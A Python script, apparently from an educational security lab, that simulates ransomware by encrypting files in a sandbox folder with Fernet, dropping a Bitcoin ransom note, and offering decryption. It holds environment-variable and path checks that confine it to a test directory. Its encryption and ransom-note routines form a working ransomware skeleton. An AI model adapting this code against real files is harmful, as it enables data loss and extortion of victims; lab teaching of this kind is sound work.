#!/usr/bin/env python3
"""Simulated Ransomware – educational only.
Encrypts files in a target folder using Fernet and creates a ransom note.
Do NOT run on real data.
"""

import os, sys, argparse
from pathlib import Path
from cryptography.fernet import Fernet

DEFAULT_TARGET = Path("ransom_test")
KEY_FILE = Path("secret.key")
NOTE_FILE = Path("README_RESCATE.txt")
FORBIDDEN_PATH_PARTS = ("onedrive", "documentos", "documents", "desktop", "area de trabalho")


def sandbox() -> Path:
    """Falha fechado: so devolve um sandbox explicito e fora de pastas pessoais."""
    if os.environ.get("DIO_LAB_ISOLATED") != "1":
        sys.exit("BLOQUEADO: defina DIO_LAB_ISOLATED=1 dentro de uma VM isolada.")
    raw = os.environ.get("DIO_LAB_SANDBOX", "")
    if not raw:
        sys.exit("BLOQUEADO: defina DIO_LAB_SANDBOX para um diretorio de teste.")
    base = Path(raw).expanduser().resolve()
    if not base.is_dir():
        sys.exit("BLOQUEADO: DIO_LAB_SANDBOX nao e um diretorio existente.")
    if any(word in str(base).lower() for word in FORBIDDEN_PATH_PARTS):
        sys.exit("BLOQUEADO: o sandbox nao pode estar em OneDrive/Documentos/Desktop.")
    return base


def checked_target(base: Path, value: Path) -> Path:
    target = value.resolve()
    if target.parent != base or target.name != DEFAULT_TARGET.name:
        sys.exit("BLOQUEADO: alvo deve ser <DIO_LAB_SANDBOX>/ransom_test.")
    return target

def gen_key():
    key = Fernet.generate_key()
    KEY_FILE.write_bytes(key)
    print(f"[+] Key saved to {KEY_FILE}")
    return key

def load_key():
    if KEY_FILE.exists():
        return KEY_FILE.read_bytes()
    return gen_key()

def create_test_files(target: Path, n=5):
    target.mkdir(parents=True, exist_ok=True)
    for i in range(1, n+1):
        (target / f"file_{i}.txt").write_text(f"Sample content {i}\n")
    print(f"[+] Created {n} test files in {target}")

def encrypt_folder(folder: Path, f: Fernet):
    for p in folder.rglob("*.*"):
        if p.is_file() and p != KEY_FILE:
            p.write_bytes(f.encrypt(p.read_bytes()))
    print(f"[+] Encrypted folder {folder}")

def decrypt_folder(folder: Path, f: Fernet):
    for p in folder.rglob("*.*"):
        if p.is_file() and p != KEY_FILE:
            try:
                p.write_bytes(f.decrypt(p.read_bytes()))
            except Exception as e:
                print(f"[!] {p}: {e}")
    print(f"[+] Decrypted folder {folder}")

def write_note():
    NOTE_FILE.write_text(
        "Your files are encrypted!\nSend 0.01 BTC to abc...\n"
    )
    print(f"[+] Ransom note created at {NOTE_FILE}")

def main():
    parser = argparse.ArgumentParser()
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("--encrypt", action="store_true")
    group.add_argument("--decrypt", action="store_true")
    parser.add_argument("--target", type=Path, default=DEFAULT_TARGET)
    parser.add_argument("--create-test", action="store_true")
    args = parser.parse_args()

    base = sandbox()
    global KEY_FILE, NOTE_FILE
    KEY_FILE = base / "secret.key"
    NOTE_FILE = base / "README_RESCATE.txt"
    target = checked_target(base, args.target)

    key = load_key()
    f = Fernet(key)

    if args.create_test:
        create_test_files(target)
    if args.encrypt:
        encrypt_folder(target, f)
        write_note()
    else:
        decrypt_folder(target, f)
        if NOTE_FILE.exists():
            NOTE_FILE.unlink()
            print("[+] Ransom note removed")

if __name__ == "__main__":
    if os.name != "nt" and os.geteuid() == 0:
        sys.exit("Do not run as root")
    main()
